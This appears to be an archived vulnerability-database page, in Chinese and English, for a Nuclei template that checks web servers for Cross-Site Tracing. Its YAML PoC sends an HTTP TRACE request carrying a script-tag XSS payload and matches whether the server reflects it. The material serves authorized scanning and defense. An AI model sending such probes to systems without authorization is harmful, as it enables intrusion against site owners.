---
title: 'cross-site-tracing-xss: Cross Site Tracing - Cross-Site Scripting'
cve: ''
severity: 低危
type: ''
vendor: ''
product: cross sitetracing xss
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cross-site-tracing-xss.yaml
biupoc_url: https://poc.biu.life/ti/iGz3GtLufTKB7E4xxOjSDO2s3BIGTe_-BCuROSq3o8_vrZ4iToiT2K8cEOVCt6265X5DbxvA0LiiYFEyThIxwg88CMF3WpN5_Q
references:
- https://owasp.org/www-community/attacks/Cross_Site_Tracing
- https://www.radware.com/cyberpedia/application-security/cross-site-tracing-xst/
- https://medium.com/@tushar_rs_/cross-site-tracing-attack-xst-5aa519658b7a
- https://capec.mitre.org/data/definitions/107.html
- https://pentest-tools.com/vulnerabilities-exploits/cross-site-tracing-cross-site-scripting_28383
- https://github.com/1N3/XSSTracer
- https://appcheck-ng.com/cross-site-tracing-xst/
- https://www.cobalt.io/vulnerability-wiki/v5-validation-sanitization/cross-site-tracing-xst
- https://security.stackexchange.com/questions/215826/is-it-still-possible-to-use-http-trace-for-xss-in-modern-web-browsers
- https://www.sans.org/white-papers/1140/
---

# cross-site-tracing-xss: Cross Site Tracing - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iGz3GtLufTKB7E4xxOjSDO2s3BIGTe_-BCuROSq3o8_vrZ4iToiT2K8cEOVCt6265X5DbxvA0LiiYFEyThIxwg88CMF3WpN5_Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：cross sitetracing xss
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

Cross-site scripting vulnerability was discovered via HTTP TRACE method reflection. The TRACE method reflects the request body back in the response, which can beexploited for XSS attacks when user input is reflected without proper sanitization.

## PoC

```yaml
id: cross-site-tracing-xss

info:
  name: Cross Site Tracing - Cross-Site Scripting
  author: ritikchaddha
  severity: low
  description: |
    Cross-site scripting vulnerability was discovered via HTTP TRACE method reflection. The TRACE method reflects the request body back in the response, which can beexploited for XSS attacks when user input is reflected without proper sanitization.
  reference:
    - https://medium.com/@tushar_rs_/cross-site-tracing-attack-xst-5aa519658b7a
    - https://www.owasp.org/index.php/Cross_Site_Tracing
  classification:
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,trace,generic,vuln

http:
  - raw:
      - |
        TRACE / HTTP/1.1
        Host: {{Hostname}}
        Header: <script>alert(document.domain)</script>
        Content-Length: 27

        <script>alert(document.domain)</script>

    matchers-condition: and
    matchers:
      - type: word
        part: response
        words:
          - "Header: <script>alert(document.domain)</script>"
          - "TRACE"
        condition: and

      - type: word
        part: header
        words:
          - "text/html"
          - "message/http"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502210091650eeaa389f6de43ea27aad371caf9877c97a2d5e5e39611deb1d98dc878b402201283f3bd63cbd6f81ebf1e245ad0b71e573a65e430beeebc49f6836f0e4b78fa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_cross-site-tracing-xss-cross-site-tracing-cross-site-scripting.yaml`](../../pocs/2026/2026_cross-site-tracing-xss-cross-site-tracing-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/cross-site-tracing-xss.yaml
- https://owasp.org/www-community/attacks/Cross_Site_Tracing
- https://www.radware.com/cyberpedia/application-security/cross-site-tracing-xst/
- https://medium.com/@tushar_rs_/cross-site-tracing-attack-xst-5aa519658b7a
- https://capec.mitre.org/data/definitions/107.html
- https://pentest-tools.com/vulnerabilities-exploits/cross-site-tracing-cross-site-scripting_28383
- https://github.com/1N3/XSSTracer
- https://appcheck-ng.com/cross-site-tracing-xst/
- https://www.cobalt.io/vulnerability-wiki/v5-validation-sanitization/cross-site-tracing-xst
- https://security.stackexchange.com/questions/215826/is-it-still-possible-to-use-http-trace-for-xss-in-modern-web-browsers
- https://www.sans.org/white-papers/1140/
